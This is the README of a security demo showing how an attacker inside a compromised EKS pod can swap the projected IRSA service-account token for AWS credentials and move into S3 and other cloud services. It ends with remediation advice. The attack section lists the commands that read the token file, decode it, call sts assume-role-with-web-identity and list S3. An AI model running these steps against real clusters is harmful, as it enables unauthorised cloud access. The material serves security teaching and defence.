# Demo 30: Service Account Token to Cloud Pivot

## Overview

Demonstrates how an attacker who compromises a pod in an EKS cluster can use the pod's IRSA (IAM Roles for Service Accounts) projected token to pivot from Kubernetes into AWS, gaining access to cloud resources like S3, DynamoDB, or other AWS services.

## Attack Vector

AWS EKS with IRSA projects a web identity token into pods that have an annotated service account. This token can be exchanged for temporary AWS credentials via `sts:AssumeRoleWithWebIdentity`. If the IAM role has overly broad permissions, an attacker who gains code execution in a pod can access arbitrary AWS resources.

## Prerequisites

This demo is conceptual and designed for EKS environments. It cannot run on minikube, but the attack script walks through each step to understand the technique.

For a live demo, you need:
- An EKS cluster with IRSA configured
- A pod running with an IRSA-annotated service account
- AWS CLI installed in the pod (or curl for manual API calls)

## Running the Demo

```bash
# Review the attack flow
bash attack.sh

# On a real EKS cluster, from inside a compromised pod:
# 1. Check for projected tokens
ls /var/run/secrets/eks.amazonaws.com/serviceaccount/
env | grep AWS

# 2. Decode the JWT to see the role
TOKEN=$(cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token)
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# 3. Exchange for AWS credentials
aws sts assume-role-with-web-identity \
  --role-arn "$AWS_ROLE_ARN" \
  --role-session-name compromised \
  --web-identity-token "$TOKEN"

# 4. Access AWS resources
aws s3 ls
```

## What This Proves

- Kubernetes service account tokens can be exchanged for cloud IAM credentials
- Over-privileged IAM roles allow lateral movement from K8s to cloud
- Pod compromise becomes a cloud compromise
- The same pattern applies to GKE (Workload Identity) and AKS (Azure AD Pod Identity)

## Remediation

1. **Scope IAM roles** to minimum required permissions (least privilege)
2. **Restrict IRSA trust policies** to specific namespaces and service accounts:
   ```json
   {
     "Condition": {
       "StringEquals": {
         "oidc.eks.region.amazonaws.com/id/EXAMPLED539D4633E53DE1B71EXAMPLE:sub": "system:serviceaccount:my-namespace:my-sa"
       }
     }
   }
   ```
3. **Enable CloudTrail alerting** on `AssumeRoleWithWebIdentity` calls
4. **Audit service account annotations** for unexpected IRSA bindings
5. **Use VPC endpoints** to limit what AWS services pods can reach

## Cleanup

No persistent resources are created by this demo.
